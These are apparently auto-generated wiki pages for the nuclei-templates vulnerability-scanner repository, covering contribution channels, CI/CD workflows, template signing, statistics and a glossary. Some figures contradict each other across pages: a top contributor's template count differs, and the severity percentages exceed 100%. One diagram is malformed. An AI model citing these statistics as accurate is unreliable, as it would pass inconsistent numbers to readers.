The `@pdnuclei` Twitter account broadcasts:

- New template releases and major updates [README.md:100]().
- Security research highlights from community templates.
- Project milestones and statistics.
- Call for contributions on emerging vulnerabilities.

Sources: [README.md:12](), [README.md:100]()

### Documentation Portal

The official documentation at `https://docs.projectdiscovery.io` offers:

- Templating guide for writing custom templates [README.md:79]().
- FAQ section covering common template questions [README.md:21]().
- Detailed guides for building new templates [README.md:79]().

Sources: [README.md:17](), [README.md:21](), [README.md:79]()

---

## Contribution Channels

The repository accepts contributions through four distinct channels, each designed for a specific type of input.

### Pull Request Submissions

Pull requests are the primary mechanism for contributing new templates or modifications to existing ones [README.md:29](). Contributors are encouraged to follow the `PULL_REQUEST_TEMPLATE.md` which requires:
- PR Information (Motivation, References) [PULL_REQUEST_TEMPLATE.md:1-8]().
- Template validation status (True Positive/False Positive testing) [PULL_REQUEST_TEMPLATE.md:9-16]().
- Debug output or screenshots [PULL_REQUEST_TEMPLATE.md:17-21]().

Sources: [README.md:29](), [PULL_REQUEST_TEMPLATE.md:1-21]()

### Issue-Based Submissions

The repository provides specialized issue templates to streamline community input:
- **Template Submission**: Using `submit-template.md` to propose a new detection [README.md:86]().
- **Feature Requests**: Using `feature_request.md` for engine or repository enhancements [README.md:86]().
- **Bug Reports**: Using `bug_report.md` for template errors or false positives [README.md:86]().

Sources: [README.md:29](), [README.md:86]()

---

## Contribution Workflow

The following diagram bridges the natural language contribution process with the specific files and automated entities involved in the pipeline.

### Submission and Validation Flow

```mermaid
graph TB
    subgraph "Submission Space"
        CONTRIBUTOR["Community Contributor"]
        PR_TMPL["PULL_REQUEST_TEMPLATE.md"]
        ISSUE_TMPL["submit-template.md"]
    end
    
    subgraph "Automated Pipeline (Code Entity Space)"
        LINT["YAML Lint<br/>(GitHub Action)"]
        VAL_CMD["'nuclei -validate'<br/>(Template Validation)"]
        CHECK_SCRIPT["template-checksum.py<br/>(Integrity Check)"]
        STATS_SCRIPT["update-readme.py<br/>(Metadata Update)"]
    end
    
    subgraph "Review & Integration"
        MAINTAINER["Maintainer Review"]
        SIGN_ACTION["template-sign<br/>(GitHub Action)"]
        MERGE["Merge to Main"]
    end
    
    CONTRIBUTOR --> PR_TMPL
    CONTRIBUTOR --> ISSUE_TMPL
    PR_TMPL --> LINT
    ISSUE_TMPL --> MAINTAINER
    
    LINT --> VAL_CMD
    VAL_CMD --> MAINTAINER
    MAINTAINER --> MERGE
    
    MERGE --> SIGN_ACTION
    SIGN_ACTION --> CHECK_SCRIPT
    CHECK_SCRIPT --> STATS_SCRIPT
    STATS_SCRIPT --> README["README.md Update"]
```

**Contribution Workflow: From Submission to Publication**

Sources: [README.md:29-86](), [PULL_REQUEST_TEMPLATE.md:1-21](), [.github/scripts/update-readme.py:46-56](), [http/exposures/tokens/jwk-json-leak.yaml:49]() (showing digest/signature)

### Review and Feedback
If any validation stage fails, maintainers provide feedback based on the output of the automated CI/CD workflows. Contributors are expected to validate their templates against actual systems (True Positive) and patched systems (False Positive) as outlined in the PR requirements [PULL_REQUEST_TEMPLATE.md:14-15]().

---

## Top Contributors and Recognition

The repository maintains a high level of transparency regarding community impact through automated statistics generation.

### Contributor Metadata
The file `contributors.json` stores metadata for active contributors, including their GitHub, Twitter, and LinkedIn profiles, allowing for proper attribution [contributors.json:1-111]().

### Top 10 Statistics
The project tracks the top contributors and template categories, which are automatically injected into the `README.md` via the `update-readme.py` script [.github/scripts/update-readme.py:12-15]().

| Rank | Author | Template Count |
|------|--------|----------------|
| 1 | dhiyaneshdk | 1,894 |
| 2 | daffainfo | 905 |
| 3 | princechaddha | 854 |
| 4 | dwisiswant0 | 805 |
| 5 | ritikchaddha | 678 |
| 6 | pussycat0x | 675 |
| 7 | pikpikcu | 353 |
| 8 | pdteam | 314 |
| 9 | pdresearch | 275 |
| 10 | iamnoooob | 263 |

Sources: [README.md:59-68](), [.github/scripts/update-readme.py:12-15](), [contributors.json:1-81]()

---

## Community Interaction Model

The following diagram maps community platforms to the code-driven update cycle.

### Platform Interaction and Data Flow

```mermaid
graph LR
    subgraph "Community Platforms"
        DISCORD["Discord Community"]
        TWITTER["Twitter @pdnuclei"]
        GH_DISC["GitHub Discussions"]
    end

    subgraph "Code-Driven Updates"
        TPL_STATS["TEMPLATES-STATS.json"]
        KEV_STATS["count-kev-stats.py"]
        README_TMPL["README.tmpl"]
    end

    subgraph "Output Entities"
        README["README.md"]
        KEV_BADGE["KEV Coverage Badge"]
    end

    DISCORD -- "Feedback" --> GH_DISC
    GH_DISC -- "Feature Request" --> README_TMPL
    KEV_STATS -- "Calculates KEV" --> TPL_STATS
    TPL_STATS -- "Injects Stats" --> README_TMPL
    README_TMPL -- "update-readme.py" --> README
    README -- "Broadcasts" --> TWITTER
    README -- "Displays" --> KEV_BADGE
```

**Platform Integration: Data Flow from Community to Documentation**

Sources: [README.md:12-23](), [.github/scripts/README.tmpl:41-51](), [.github/scripts/update-readme.py:17-44]()

---

## Licensing and Contribution Terms

The project is powered by major contributions from the community [README.md:85](). By contributing, users ensure that the list of security detection templates remains current and comprehensive. Contributors are encouraged to adhere to the best practices for YAML syntax and ensure templates are tested before submission [http/credential-stuffing/README.md:70]().

Sources: [README.md:85](), [http/credential-stuffing/README.md:70]()

---

# Page: Automation and CI/CD Workflows

# Automation and CI/CD Workflows

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [.github/scripts/README.tmpl](.github/scripts/README.tmpl)
- [.github/scripts/README_CN.tmpl](.github/scripts/README_CN.tmpl)
- [.github/scripts/README_JA.tmpl](.github/scripts/README_JA.tmpl)
- [.github/scripts/README_KR.tmpl](.github/scripts/README_KR.tmpl)
- [.github/scripts/count-kev-stats.py](.github/scripts/count-kev-stats.py)
- [.github/scripts/update-readme.py](.github/scripts/update-readme.py)
- [.github/scripts/wordpress-plugins-update-requirements.txt](.github/scripts/wordpress-plugins-update-requirements.txt)
- [.github/scripts/wordpress-plugins-update.py](.github/scripts/wordpress-plugins-update.py)
- [.github/workflows/autoassign.yml](.github/workflows/autoassign.yml)
- [.github/workflows/cve2json.yml](.github/workflows/cve2json.yml)
- [.github/workflows/new-templates.yml](.github/workflows/new-templates.yml)
- [.github/workflows/readme-update.yml](.github/workflows/readme-update.yml)
- [.github/workflows/template-checksum.yml](.github/workflows/template-checksum.yml)
- [.github/workflows/template-sign.yml](.github/workflows/template-sign.yml)
- [.github/workflows/templateman.yml](.github/workflows/templateman.yml)
- [.github/workflows/templates-stats.yml](.github/workflows/templates-stats.yml)
- [.github/workflows/tests.yml](.github/workflows/tests.yml)
- [.github/workflows/wordpress-plugins-update.yml](.github/workflows/wordpress-plugins-update.yml)
- [PULL_REQUEST_TEMPLATE.md](PULL_REQUEST_TEMPLATE.md)
- [README.md](README.md)
- [README_CN.md](README_CN.md)
- [README_JA.md](README_JA.md)
- [README_KR.md](README_KR.md)
- [http/credential-stuffing/README.md](http/credential-stuffing/README.md)

</details>



This page documents the GitHub Actions-based automation system that orchestrates template lifecycle management, quality control, metadata generation, and community contribution workflows. The nuclei-templates repository employs 17 workflows to ensure template integrity, generate metadata artifacts, and manage community contributions.

## Overview of the Automation System

The automation architecture follows a dependency chain where validation occurs first, followed by signing, metadata generation, and finally documentation updates. This sequential execution prevents downstream workflows from operating on invalid templates.

**Workflow Execution Context**

```mermaid
graph TB
    subgraph "Trigger_Events"
        PUSH["Push to main<br/>(YAML changes)"]
        PR["Pull Request<br/>(New templates)"]
        CRON["Daily Cron<br/>(Scheduled)"]
        MANUAL["Workflow Dispatch<br/>(Manual)"]
        TAG["Tag Push<br/>(Release)"]
    end
    
    subgraph "Validation_Stage"
        LINT[".github/workflows/tests.yml<br/>lint job"]
        VALIDATE[".github/workflows/tests.yml<br/>validate job"]
        WEAKCHECK[".github/workflows/tests.yml<br/>weak-matcher-checks job"]
    end
    
    subgraph "Signing_Stage"
        LINUXSIGN[".github/workflows/template-sign.yml<br/>linux-sign job"]
        WINSIGN[".github/workflows/template-sign.yml<br/>windows-sign job"]
    end
    
    subgraph "Metadata_Stage"
        CHECKSUM[".github/workflows/template-checksum.yml"]
        NEWLIST[".github/workflows/new-templates.yml"]
        CVE2JSON[".github/workflows/cve2json.yml"]
    end
    
    subgraph "Statistics_Stage"
        STATS[".github/workflows/templates-stats.yml"]
        README[".github/workflows/readme-update.yml"]
    end
    
    PR --> LINT
    LINT --> VALIDATE
    LINT --> WEAKCHECK
    
    PUSH --> LINUXSIGN
    LINUXSIGN --> WINSIGN
    WINSIGN --> CHECKSUM
    WINSIGN --> NEWLIST
    WINSIGN --> CVE2JSON
    
    TAG --> STATS
    STATS --> README
    
    CRON --> WPPLUGINS[".github/workflows/wordpress-plugins-update.yml"]
    MANUAL --> TEMPLATEMAN[".github/workflows/templateman.yml"]
```

Sources: [.github/workflows/tests.yml:1-84](), [.github/workflows/template-sign.yml:1-71](), [.github/workflows/template-checksum.yml:1-34](), [.github/workflows/cve2json.yml:1-32](), [.github/workflows/templates-stats.yml:1-40]()

## Validation Pipeline

The validation pipeline executes three distinct quality checks before templates reach the main branch. This process prevents false positives and ensures template quality.

### YAML Lint Stage
The `lint` job uses `karancode/yamllint-github-action@v2.1.1` to validate YAML syntax against the `.yamllint` configuration [ .github/workflows/tests.yml:10-19](). This check runs on all pull requests modifying YAML files [ .github/workflows/tests.yml:4-6]().

### Nuclei Validate Stage
The `validate` job depends on successful linting and executes `nuclei -validate` against all templates using the `projectdiscovery/nuclei-action@v3` [ .github/workflows/tests.yml:21-31]().

```bash
nuclei -duc -validate -lfa -ud $GITHUB_WORKSPACE -w workflows/ -et .github/ -ept code -et helpers/payloads/
```
The command uses `-lfa` to load all templates for full validation and `-et` to exclude directories like `.github/` and `helpers/payloads/` [ .github/workflows/tests.yml:31-31]().

### Weak Matcher Honeypot Testing
The `weak-matcher-checks` job identifies templates with overly broad matchers by testing them against a honeypot server (`http://honey.scanme.sh`) [ .github/workflows/tests.yml:33-41](). It uses `dorny/paths-filter@v4` to isolate changed files [ .github/workflows/tests.yml:44-54](). If weak matchers are detected, the workflow adds a `false-positive` label and posts a comment to the PR [ .github/workflows/tests.yml:64-83]().

Sources: [.github/workflows/tests.yml:1-84]()

## Template Signing System

Template signing ensures that templates haven't been tampered with. It occurs in two phases: Linux-based signing for the entire repository, followed by Windows-specific re-signing for audit templates.

**Signing Workflow Data Flow**

```mermaid
graph LR
    PUSH["Push to main"]
    
    subgraph "linux-sign_Job"
        LINUX_EXEC["nuclei -sign"]
        LINUX_COMMIT["projectdiscovery/actions/commit@v1"]
    end
    
    subgraph "windows-sign_Job"
        WIN_EXEC["nuclei -sign code/windows/audit"]
        WIN_COMMIT["git commit -m re-sign"]
    end
    
    PUSH --> LINUX_EXEC
    LINUX_EXEC --> LINUX_COMMIT
    LINUX_COMMIT --> WIN_EXEC
    WIN_EXEC --> WIN_COMMIT
```

The `linux-sign` job uses secrets `NUCLEI_USER_CERTIFICATE` and `NUCLEI_USER_PRIVATE_KEY` to sign all templates [ .github/workflows/template-sign.yml:21-24](). The `windows-sign` job depends on `linux-sign` and specifically re-signs `code/windows/audit` templates on a `windows-latest` runner to ensure cryptographic consistency across OS line-endings [ .github/workflows/template-sign.yml:35-52]().

Sources: [.github/workflows/template-sign.yml:1-71]()

## Metadata and Statistics Workflows

### CVE Metadata Aggregation
The `cve2json.yml` workflow compiles CVE templates into a central `cves.json` file. It executes a Go script at `.github/scripts/yaml2json/main.go` which parses directories including `http/cves/`, `network/cves/`, and `javascript/cves/` [ .github/workflows/cve2json.yml:20-21](). It also generates an MD5 checksum for the resulting JSON [ .github/workflows/cve2json.yml:22-22]().

### Template Statistics
The `templates-stats.yml` workflow generates reports on template distribution by tag, author, directory, and severity [ .github/workflows/templates-stats.yml:17-30](). It outputs `TEMPLATES-STATS.md`, `TEMPLATES-STATS.json`, and `TOP-10.md` [ .github/workflows/templates-stats.yml:20-29]().

### Template Checksum Generation
The `template-checksum.yml` workflow uses `projectdiscovery/actions/generate/checksum@v1` to maintain `templates-checksum.txt`, providing a SHA-based registry for all YAML files [ .github/workflows/template-checksum.yml:11-23]().

Sources: [.github/workflows/cve2json.yml:1-32](), [.github/workflows/templates-stats.yml:1-40](), [.github/workflows/template-checksum.yml:1-34]()

## Content Automation

### WordPress Plugin Updates
The repository automatically maintains detection templates for the top 200 WordPress plugins via a daily cron job [ .github/workflows/wordpress-plugins-update.yml:3-5]().

**WordPress Scraper Implementation**
The Python script `.github/scripts/wordpress-plugins-update.py` performs the following:
1. Scrapes the most popular plugins from `wordpress.org/plugins/browse/popular/` [ .github/scripts/wordpress-plugins-update.py:33-42]().
2. Accesses the SVN repository for each plugin to read `readme.txt` [ .github/scripts/wordpress-plugins-update.py:73-86]().
3. Extracts the "Stable tag" version using regex `(?i)Stable.tag:\s+([\w.]+)` [ .github/scripts/wordpress-plugins-update.py:89-91]().
4. Generates a YAML template and a version helper file [ .github/scripts/wordpress-plugins-update.py:112-181]().

The generated templates use a DSL matcher to compare the detected version on a target against the "last_version" payload stored in the `helpers/` directory [ .github/scripts/wordpress-plugins-update.py:149-160]().

Sources: [.github/scripts/wordpress-plugins-update.py:1-185](), [.github/workflows/wordpress-plugins-update.yml:1-35]()

## Community and Contribution Automation

### Auto-Assignment Algorithm
The `autoassign.yml` workflow manages the distribution of issues and PRs among maintainers. It uses a "least recent then fewest in lookback" picker to ensure fair load balancing [ .github/workflows/autoassign.yml:45-65]().

**Maintainer Selection Logic**
```javascript
// From autoassign.yml:54-65
function pick(countsMap, lastMap, exclude=new Set()){
  const cands = [...countsMap.keys()].filter(x => !exclude.has(x));
  if (!cands.length) return null;
  cands.sort((a,b)=>{
    const ca=countsMap.get(a)||0, cb=countsMap.get(b)||0;
    if (ca!==cb) return ca-cb;
    const ta=lastMap.get(a)?.getTime()||0, tb=lastMap.get(b)?.getTime()||0;
    if (ta!==tb) return ta-tb;
    return a.localeCompare(b);
  });
  return cands[0];
}
```
The script builds statistics by paginating through recent issues and PRs (default 7-day lookback) to determine the current workload of each maintainer in the `ISSUE_ASSIGNEES` and `REVIEW_POOL` [ .github/workflows/autoassign.yml:31-43]().

Sources: [.github/workflows/autoassign.yml:1-165]()

---

# Page: Template Statistics and Metrics

# Template Statistics and Metrics

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [.github/scripts/README.tmpl](.github/scripts/README.tmpl)
- [.github/scripts/README_CN.tmpl](.github/scripts/README_CN.tmpl)
- [.github/scripts/README_JA.tmpl](.github/scripts/README_JA.tmpl)
- [.github/scripts/README_KR.tmpl](.github/scripts/README_KR.tmpl)
- [.github/scripts/count-kev-stats.py](.github/scripts/count-kev-stats.py)
- [.github/scripts/update-readme.py](.github/scripts/update-readme.py)
- [PULL_REQUEST_TEMPLATE.md](PULL_REQUEST_TEMPLATE.md)
- [README.md](README.md)
- [README_CN.md](README_CN.md)
- [README_JA.md](README_JA.md)
- [README_KR.md](README_KR.md)
- [TEMPLATES-STATS.json](TEMPLATES-STATS.json)
- [TEMPLATES-STATS.md](TEMPLATES-STATS.md)
- [TOP-10.md](TOP-10.md)
- [http/credential-stuffing/README.md](http/credential-stuffing/README.md)

</details>



## Purpose and Scope

This page documents the template statistics and metrics system within the nuclei-templates repository. This system aggregates and categorizes metadata about the 11,997+ templates, providing multiple views for analysis, discovery, and documentation purposes. The statistics track templates across five primary dimensions: tags, authors, directories, severity levels, and protocol types.

The repository maintains automated workflows to keep these metrics current, ensuring that the community and maintainers have an accurate overview of the project's coverage, especially regarding Known Exploited Vulnerabilities (KEV).

## Statistics File Overview

The repository maintains three primary statistics files that are automatically generated and updated via GitHub Actions:

| File | Format | Purpose | Update Frequency |
|------|--------|---------|------------------|
| `TEMPLATES-STATS.md` | Markdown Table | Human-readable statistics with full listings | On template merge |
| `TEMPLATES-STATS.json` | JSON | Machine-readable structured data for integration | On template merge |
| `TOP-10.md` | Markdown Table | Condensed top-10 view for `README.md` | On template merge |

**Diagram: Statistics File Generation Flow**

```mermaid
graph TB
    ["Template Merge<br/>to main branch"] --> WORKFLOW[".github/workflows/template-stats.yml"]
    WORKFLOW --> SCRIPT[".github/scripts/update-readme.py"]
    
    subgraph "Data Generation"
        SCRIPT --> KEV_SCRIPT[".github/scripts/count-kev-stats.py"]
        SCRIPT --> TEMPL[".github/scripts/README.tmpl"]
    end
    
    KEV_SCRIPT --> JSON["TEMPLATES-STATS.json"]
    KEV_SCRIPT --> MD["TEMPLATES-STATS.md"]
    
    JSON --> TOP10["TOP-10.md"]
    TOP10 --> README["README.md"]
    TEMPL --> README
    
    MD -.referenced by.-> README
```
Sources: [README.md:35-37](), [.github/scripts/update-readme.py:46-56](), [.github/scripts/count-kev-stats.py:1-20]()

## Categorization Dimensions

The statistics system categorizes templates across five orthogonal dimensions, creating a multi-dimensional index for template discovery.

### Tag-Based Categorization
Templates are organized by tag frequency. Tags enable functional grouping independent of file location. The `vuln` and `cve` tags represent the largest categories.

**Top Tags by Count (Sample):**
| Tag | Count | Description |
|-----|-------|-------------|
| `vuln` | 6,621 | General vulnerability templates |
| `cve` | 4,221 | CVE-specific vulnerability templates |
| `discovery` | 3,717 | Asset and technology discovery |
| `vkev` | 1,769 | VulnCheck Known Exploited Vulnerabilities |
| `wordpress` | 1,643 | WordPress-specific templates |

Sources: [TEMPLATES-STATS.md:3-7](), [TEMPLATES-STATS.json:1]()

### Author-Based Categorization
The system tracks template authorship, highlighting top contributors. This data is extracted from the `info.author` field in the template YAML.

**Top Contributors:**
```mermaid
graph LR
    subgraph "Top Contributors (Templates Authored)"
        A1["dhiyaneshdk: 2,100"]
        A2["daffainfo: 949"]
        A3["princechaddha: 867"]
        A4["dwisiswant0: 807"]
        A5["pussycat0x: 792"]
    end
    
    A1 --- B["Total Templates: 11,997"]
```
Sources: [TEMPLATES-STATS.md:3-7](), [TOP-10.md:3-7]()

### Directory-Based Categorization
Templates are physically organized into protocol-specific or functional directories. HTTP templates dominate the repository.

| Directory | Count | Primary Content |
|-----------|-------|-----------------|
| `http` | 10,890 | Web application vulnerabilities |
| `cloud` | 663 | Cloud provider security checks |
| `file` | 447 | Local file system audits |
| `code` | 286 | Static analysis/Code-based checks |
| `network` | 281 | Network protocol vulnerabilities |

Sources: [TEMPLATES-STATS.md:3-7](), [TOP-10.md:3-7]()

### Severity-Based Categorization
Templates are classified by severity level (info, low, medium, high, critical).

| Severity | Count | Percentage (Approx) |
|----------|-------|---------------------|
| `info` | 4,997 | 41.6% |
| `high` | 2,893 | 24.1% |
| `medium` | 2,789 | 23.2% |
| `critical` | 1,788 | 14.9% |

Sources: [TEMPLATES-STATS.md:3-6](), [TOP-10.md:3-6]()

## Known Exploited Vulnerabilities (KEV) Metrics

A specialized metric system tracks coverage for vulnerabilities actively exploited in the wild. This data is pulled from CISA and VulnCheck sources.

**KEV Coverage Summary:**
- **CISA KEV:** 454 templates [README.md:47]()
- **VulnCheck KEV:** 1,449 templates [README.md:48]()
- **Unique KEV Templates:** 1,496 [README.md:51]()

These metrics are calculated using the `get_kev_stats()` function in the update script, which executes a dedicated Python helper.

Sources: [.github/scripts/update-readme.py:17-44](), [README.md:41-52]()

## Statistics Generation Implementation

The generation logic relies on parsing the repository's file structure and template metadata.

**Diagram: Metadata Extraction to JSON/MD**

```mermaid
graph TD
    YAML["Template YAML File"] --> PARSE["info.author, info.tags,<br/>info.severity, file_path"]
    PARSE --> AGGREGATOR["update-readme.py / count-kev-stats.py"]
    
    subgraph "Output Formatting"
        AGGREGATOR --> JSON_OUT["TEMPLATES-STATS.json"]
        AGGREGATOR --> MD_OUT["TEMPLATES-STATS.md"]
        AGGREGATOR --> TOP_OUT["TOP-10.md"]
    end
    
    subgraph "Code Entities"
        F1["countTpl(path)"]
        F2["command(args)"]
        F3["get_top10()"]
        F4["get_kev_stats()"]
    end
    
    AGGREGATOR --- F1
    AGGREGATOR --- F2
    AGGREGATOR --- F3
    AGGREGATOR --- F4
```
Sources: [.github/scripts/update-readme.py:6-15](), [.github/scripts/update-readme.py:17-25]()

### Key Implementation Details:
- **`countTpl(path)`**: Uses `glob.glob` to return the number of files in a directory [ .github/scripts/update-readme.py:6-7]().
- **`command(args, start, end)`**: Executes shell commands (like `cat` or `tree`) and captures output for markdown embedding [.github/scripts/update-readme.py:9-10]().
- **`get_top10()`**: Reads the `TOP-10.md` file to inject statistics into the main README [.github/scripts/update-readme.py:12-15]().
- **`README.tmpl`**: A Python f-string template used to rebuild the `README.md` with dynamic metrics [.github/scripts/README.tmpl:1-98]().

## Programmatic Access (JSON)

The `TEMPLATES-STATS.json` file provides a structured view for third-party integrations or internal dashboarding. It contains arrays of objects for each dimension.

**JSON Schema Structure:**
```json
{
  "tags": [{"name": "vuln", "count": 6621}, ...],
  "authors": [{"name": "dhiyaneshdk", "count": 2100}, ...],
  "directories": [{"directory": "http", "count": 10890}, ...],
  "severities": [{"severity": "info", "count": 4997}, ...],
  "types": [{"type": "file", "count": 447}, ...]
}
```
Sources: [TEMPLATES-STATS.json:1]()

## Internationalization Support
The statistics are synchronized across multiple localized versions of the README (English, Korean, Japanese, Chinese) using specific templates:
- `README_KR.md` via `.github/scripts/README_KR.tmpl`
- `README_JA.md` via `.github/scripts/README_JA.tmpl`
- `README_CN.md` via `.github/scripts/README_CN.tmpl`

The `update-readme.py` script iterates through these localized files to ensure metrics are consistent globally.

Sources: [.github/scripts/update-readme.py:59-73](), [README_KR.md:58-71]()

---

# Page: Glossary

# Glossary

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [.github/scripts/README.tmpl](.github/scripts/README.tmpl)
- [.github/scripts/README_CN.tmpl](.github/scripts/README_CN.tmpl)
- [.github/scripts/README_JA.tmpl](.github/scripts/README_JA.tmpl)
- [.github/scripts/README_KR.tmpl](.github/scripts/README_KR.tmpl)
- [.github/scripts/count-kev-stats.py](.github/scripts/count-kev-stats.py)
- [.github/scripts/update-readme.py](.github/scripts/update-readme.py)
- [.new-additions](.new-additions)
- [PULL_REQUEST_TEMPLATE.md](PULL_REQUEST_TEMPLATE.md)
- [README.md](README.md)
- [README_CN.md](README_CN.md)
- [README_JA.md](README_JA.md)
- [README_KR.md](README_KR.md)
- [TEMPLATES-STATS.json](TEMPLATES-STATS.json)
- [TEMPLATES-STATS.md](TEMPLATES-STATS.md)
- [TOP-10.md](TOP-10.md)
- [cves.json](cves.json)
- [cves.json-checksum.txt](cves.json-checksum.txt)
- [file/logs/aspnet-framework-exceptions.yaml](file/logs/aspnet-framework-exceptions.yaml)
- [file/logs/nodejs-framework-exceptions.yaml](file/logs/nodejs-framework-exceptions.yaml)
- [helpers/wordlists/wordpress-plugins.txt](helpers/wordlists/wordpress-plugins.txt)
- [helpers/wordlists/wordpress-themes.txt](helpers/wordlists/wordpress-themes.txt)
- [http/credential-stuffing/README.md](http/credential-stuffing/README.md)
- [http/cves/2020/CVE-2020-13700.yaml](http/cves/2020/CVE-2020-13700.yaml)
- [http/cves/2023/CVE-2023-38992.yaml](http/cves/2023/CVE-2023-38992.yaml)
- [http/cves/2024/CVE-2024-23167.yaml](http/cves/2024/CVE-2024-23167.yaml)
- [http/cves/2024/CVE-2024-41667.yaml](http/cves/2024/CVE-2024-41667.yaml)
- [http/technologies/wordpress/plugins/advanced-custom-fields.yaml](http/technologies/wordpress/plugins/advanced-custom-fields.yaml)
- [http/technologies/wordpress/plugins/burst-statistics.yaml](http/technologies/wordpress/plugins/burst-statistics.yaml)
- [http/vulnerabilities/other/fumengyun-sqli.yaml](http/vulnerabilities/other/fumengyun-sqli.yaml)
- [http/vulnerabilities/yonyou/yonyou-nc-lfi.yaml](http/vulnerabilities/yonyou/yonyou-nc-lfi.yaml)
- [javascript/enumeration/minecraft-enum.yaml](javascript/enumeration/minecraft-enum.yaml)
- [network/detection/esmtp-detect.yaml](network/detection/esmtp-detect.yaml)
- [network/detection/exim-detect.yaml](network/detection/exim-detect.yaml)
- [network/detection/imap-detect.yaml](network/detection/imap-detect.yaml)
- [network/detection/totemomail-smtp-detect.yaml](network/detection/totemomail-smtp-detect.yaml)
- [network/detection/unauth-java-message-broker-detect.yaml](network/detection/unauth-java-message-broker-detect.yaml)
- [templates-checksum.txt](templates-checksum.txt)

</details>



This glossary defines the technical terms, YAML fields, and domain-specific jargon used within the `nuclei-templates` repository. It serves as a reference for onboarding engineers to understand the structure of templates and the logic behind the scanning engine.

## 1. Core Template Concepts

Templates are YAML files that define how the Nuclei engine interacts with a target. Each template is identified by a unique `id` and contains an `info` block for metadata.

### Template YAML Structure
*   **id**: A unique, kebab-case identifier for the template [http/vulnerabilities/yonyou/yonyou-nc-lfi.yaml:1-1]().
*   **info**: A mandatory block containing descriptive metadata [http/vulnerabilities/yonyou/yonyou-nc-lfi.yaml:3-20]().
    *   **name**: Human-readable title of the check.
    *   **author**: GitHub username(s) of the contributors.
    *   **severity**: The impact level (critical, high, medium, low, info) [TEMPLATES-STATS.md:3-8]().
    *   **classification**: Contains `cve-id`, `cwe-id`, and `cvss-score` [cves.json:1-5]().
    *   **tags**: Comma-separated strings used for filtering scans (e.g., `cve`, `rce`, `wordpress`) [TEMPLATES-STATS.json:1-1]().

### Protocol Types
Nuclei supports multiple protocol engines, each defined by a top-level key in the YAML:
*   **http**: For web-based requests (GET, POST, etc.) [http/vulnerabilities/yonyou/yonyou-nc-lfi.yaml:22-22]().
*   **network**: For TCP/UDP raw socket interactions [network/detection/unauth-java-message-broker-detect.yaml:14-14]().
*   **file**: For static analysis of local files or logs [file/logs/nodejs-framework-exceptions.yaml:13-13]().
*   **javascript**: For complex logic executed via a JS runtime [javascript/cves/2026/CVE-2026-0257.yaml:78-78]().
*   **cloud**: For auditing cloud infrastructure (AWS, Azure, GCP) [cloud/aws/acm/acm-cert-expired.yaml:15-15]().

**Sources:** [http/vulnerabilities/yonyou/yonyou-nc-lfi.yaml:1-38](), [TEMPLATES-STATS.md:1-15](), [network/detection/unauth-java-message-broker-detect.yaml:1-33]()

---

## 2. Matchers and Extractors

These are the primary mechanisms for determining if a vulnerability exists or for pulling data from a response.

### Matcher Types
Matchers evaluate the output of a request against specific criteria.
*   **word**: Matches specific strings in the response [network/detection/unauth-java-message-broker-detect.yaml:23-28]().
*   **regex**: Matches patterns using regular expressions [file/logs/nodejs-framework-exceptions.yaml:18-32]().
*   **dsl**: Domain Specific Language for complex logic (e.g., `status_code == 200 && contains(body, "admin")`) [http/vulnerabilities/yonyou/yonyou-nc-lfi.yaml:32-37]().
*   **status**: Matches specific HTTP response codes.

### Extractor Types
Extractors capture and display specific parts of the response in the terminal output.
*   **regex**: Captures groups from a response [network/detection/unauth-java-message-broker-detect.yaml:30-32]().
*   **json**: Extracts values from JSON responses.
*   **xpath**: Extracts data from XML/HTML documents.

### Logic Entities: Request to Matcher Flow
The following diagram illustrates how a template request results in a match or extraction.

**Data Flow: Response Processing**
```mermaid
graph TD
    subgraph "Nuclei Engine"
        A["Protocol Engine (HTTP/Network/File)"] --> B["Response Object"]
        B --> C["Matcher Execution"]
        B --> D["Extractor Execution"]
        
        subgraph "Matchers"
            C1["Word Matcher"]
            C2["Regex Matcher"]
            C3["DSL Matcher"]
        end
        
        subgraph "Extractors"
            D1["Regex Extractor"]
            D2["JSON Extractor"]
        end
        
        C --> C1
        C --> C2
        C --> C3
        
        D --> D1
        D --> D2
        
        C1 & C2 & C3 --> E{"Condition Met?"}
        E -- "Yes" --> F["Vulnerability Found Alert"]
        D1 & D2 --> G["Output Metadata"]
    end
```
**Sources:** [http/vulnerabilities/yonyou/yonyou-nc-lfi.yaml:31-37](), [network/detection/unauth-java-message-broker-detect.yaml:22-32](), [file/logs/nodejs-framework-exceptions.yaml:17-32]()

---

## 3. Specialized Terms & Jargon

*   **KEV (Known Exploited Vulnerabilities)**: Templates targeting vulnerabilities identified by CISA or VulnCheck as being actively exploited in the wild [README.md:41-51]().
*   **OAST (Out-of-Band Application Security Testing)**: Templates that require an external interaction server (like Interactsh) to detect vulnerabilities like Blind SSRF or RCE [TEMPLATES-STATS.json:1-1]().
*   **Workflow**: A YAML file that orchestrates the execution of multiple templates in a specific order (e.g., detect technology -> run specific CVEs) [workflows/phpldapadmin-workflow.yaml:79-79]().
*   **Fingerprint**: A template designed to identify a specific technology (CMS, Framework, OS) rather than a vulnerability [http/technologies/wordpress/plugins/advanced-custom-fields.yaml]().
*   **Digest**: A cryptographic signature appended to templates to ensure integrity and prevent unauthorized modifications [file/logs/nodejs-framework-exceptions.yaml:33-33]().
*   **Exposed Panel**: A category of templates detecting administrative login interfaces that should not be public [http/exposed-panels/baserow-login-panel.yaml:59-59]().

---

## 4. System Mapping: YAML to Code Entities

This diagram maps YAML field names to the conceptual logic they trigger within the repository's ecosystem.

**Mapping: Template Definition to Engine Action**
```mermaid
graph LR
    subgraph "YAML Field (Natural Language)"
        ID["id: 'cve-2024-xxxx'"]
        TAGS["tags: 'rce, cve'"]
        RAW["http: - raw: [...]"]
        MATCH["matchers: - type: dsl"]
        INFO["info: severity: high"]
    end

    subgraph "Code Entity Space (Nuclei Implementation)"
        ID_EXEC["Template ID Indexer"]
        TAG_FILTER["Tag-Based Selection Engine"]
        HTTP_CLIENT["Raw HTTP Request Builder"]
        DSL_EVAL["DSL Expression Evaluator"]
        ALERT_GEN["Severity-Weighted Reporter"]
    end

    ID --> ID_EXEC
    TAGS --> TAG_FILTER
    RAW --> HTTP_CLIENT
    MATCH --> DSL_EVAL
    INFO --> ALERT_GEN
```
**Sources:** [http/vulnerabilities/yonyou/yonyou-nc-lfi.yaml:1-38](), [TEMPLATES-STATS.json:1-1](), [cves.json:1-10]()

---

## 5. Metadata and Statistics Files

